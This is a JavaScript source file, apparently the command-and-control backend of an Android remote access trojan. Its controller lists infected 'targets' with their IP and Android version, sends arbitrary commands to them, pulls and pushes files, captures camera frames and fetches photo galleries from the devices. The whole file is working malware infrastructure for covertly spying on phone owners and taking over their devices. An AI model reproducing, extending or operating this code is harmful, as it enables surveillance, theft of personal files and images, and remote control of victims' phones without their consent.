const crypto = require('crypto');
const { devices, cameraFrames, getIO, ratEvents, getDeviceListForUid, broadcastToUid } = require('../services/rat.service');
const logger = require('../utils/logger');

const ratController = {
  // GET /api/list-targets
  listTargets: (req, res) => {
    const list = Object.entries(devices)
      .filter(([id, d]) => d.uid === req.uid)
      .map(([id, d]) => ({
        id: d.id,
        model: d.model || d.name || 'Unknown',
        name: d.name || d.model || 'Unknown',
        ip: d.ip || '0.0.0.0',
        battery: d.battery || 0,
        status: d.status || 'Offline',
        lastSeen: d.lastSeen || new Date().toISOString(),
        release: d.androidVersion || 'Unknown',
        androidVersion: d.androidVersion || 'Unknown'
      }));
    res.json(list);
  },

  // POST /api/command/:deviceId
  sendCommand: (req, res) => {
    const { deviceId } = req.params;
    const { command, value } = req.body;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    if (command === 'getStatus') {
      // Client tidak memiliki handler 'getStatus'; segarkan daftar perangkat
      // untuk panel pemilik agar status terbaru langsung dikirim.
      broadcastToUid(req.uid, 'devices:update', getDeviceListForUid(req.uid));
      return res.json({ ok: true, command, deviceId });
    }

    io.to(`device:${deviceId}`).emit('command', { command, value: value || '' });

    if (command === 'camera' || command === 'liveCamera') {
      delete cameraFrames[deviceId];
      let attempts = 0;
      const maxAttempts = 10;
      let frameReceived = false;
      const checkInterval = setInterval(() => {
        attempts++;
        const frame = cameraFrames[deviceId];
        if (frame) {
          clearInterval(checkInterval);
          frameReceived = true;
          logger.info('RAT', `Camera frame received for ${deviceId}`);
          res.json({ ok: true, command, deviceId, frame });
        } else if (attempts >= maxAttempts) {
          clearInterval(checkInterval);
          if (!frameReceived) {
            res.status(408).json({ error: 'Timeout waiting for camera frame' });
          }
        }
      }, 500);
      return;
    }

    res.json({ ok: true, command, deviceId });
  },

  // GET /api/get-response/:deviceId
  getResponse: (req, res) => {
    const { deviceId } = req.params;
    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    const data = target[1].lastResponse || {};
    res.json({ data });
  },

  // POST /api/download-file
  downloadFile: (req, res) => {
    const { deviceId, path: filePath } = req.body;
    const io = getIO();
    if (!deviceId || !filePath) return res.status(400).json({ error: 'Missing params' });

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    const reqId = crypto.randomBytes(8).toString('hex');
    let settled = false;

    const cleanup = () => {
      clearTimeout(timer);
      ratEvents.off('device:filedata', onFileData);
    };

    const onFileData = (data) => {
      if (!data || data.reqId !== reqId || settled) return;
      settled = true;
      cleanup();
      if (data.deviceId && data.deviceId !== deviceId) {
        return res.status(403).json({ error: 'Unauthorized' });
      }
      if (data.error || !data.base64) {
        return res.status(404).json({ error: data.error || 'File tidak ditemukan' });
      }
      res.json({
        status: 'success',
        content: data.base64,
        mime: data.mime || 'application/octet-stream',
        name: filePath.split('/').pop()
      });
    };

    const timer = setTimeout(() => {
      if (settled) return;
      settled = true;
      cleanup();
      res.status(408).json({ error: 'Timeout waiting for file' });
    }, 15000);

    ratEvents.on('device:filedata', onFileData);

    io.to(`device:${deviceId}`).emit('command', {
      command: 'downloadFile',
      value: JSON.stringify({ path: filePath, reqId })
    });
  },

  // POST /api/upload-file
  uploadFile: (req, res) => {
    const { deviceId, path, content } = req.body;
    const io = getIO();
    if (!deviceId || !path || !content) return res.status(400).json({ error: 'Missing params' });

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'uploadFile',
      value: JSON.stringify({ path, content })
    });
    res.json({ status: 'success' });
  },

  // POST /api/request-screenshot/:deviceId
  requestScreenshot: (req, res) => {
    const { deviceId } = req.params;
    const { facing } = req.body;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'camera',
      value: facing || 'front'
    });

    setTimeout(() => {
      const frame = cameraFrames[deviceId];
      if (frame) {
        res.json({ ok: true, frame });
      } else {
        res.status(404).json({ error: 'No frame received within timeout' });
      }
    }, 3000);
  },

  // GET /api/screenshot/:deviceId
  getScreenshot: (req, res) => {
    const { deviceId } = req.params;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Unauthorized' });

    const frame = cameraFrames[deviceId];
    if (!frame) {
      io.to(`device:${deviceId}`).emit('command', {
        command: 'camera',
        value: 'front'
      });
      setTimeout(() => {
        const retryFrame = cameraFrames[deviceId];
        if (retryFrame) {
          res.json({ ok: true, frame: retryFrame });
        } else {
          res.status(404).json({ error: 'No frame available' });
        }
      }, 2500);
      return;
    }

    res.json({ ok: true, frame });
  },

  // GET /api/live-camera/:deviceId
  liveCamera: (req, res) => {
    const { deviceId } = req.params;
    const { facing } = req.query;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'camera',
      value: facing || 'front'
    });

    setTimeout(() => {
      const frame = cameraFrames[deviceId];
      if (frame) {
        res.json({ ok: true, frame });
      } else {
        res.status(404).json({ error: 'No frame received within timeout' });
      }
    }, 2000);
  },

  // GET /api/gallery/:deviceId
  getGallery: (req, res) => {
    const { deviceId } = req.params;
    const io = getIO();

    const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
    if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

    io.to(`device:${deviceId}`).emit('command', {
      command: 'getGallery',
      value: ''
    });

    let settled = false;

    const cleanup = () => {
      clearTimeout(timer);
      ratEvents.off('device:gallery', galleryListener);
    };

    const galleryListener = (data) => {
      if (!data || data.deviceId !== deviceId || settled) return;
      settled = true;
      cleanup();
      res.json({ photos: data.photos || [], error: data.error });
    };

    const timer = setTimeout(() => {
      if (settled) return;
      settled = true;
      cleanup();
      res.status(408).json({ error: 'Timeout waiting for gallery' });
    }, 20000);

    ratEvents.on('device:gallery', galleryListener);

    io.to(`device:${deviceId}`).emit('command', {
      command: 'getGallery',
      value: ''
    });
  }
};

module.exports = ratController;
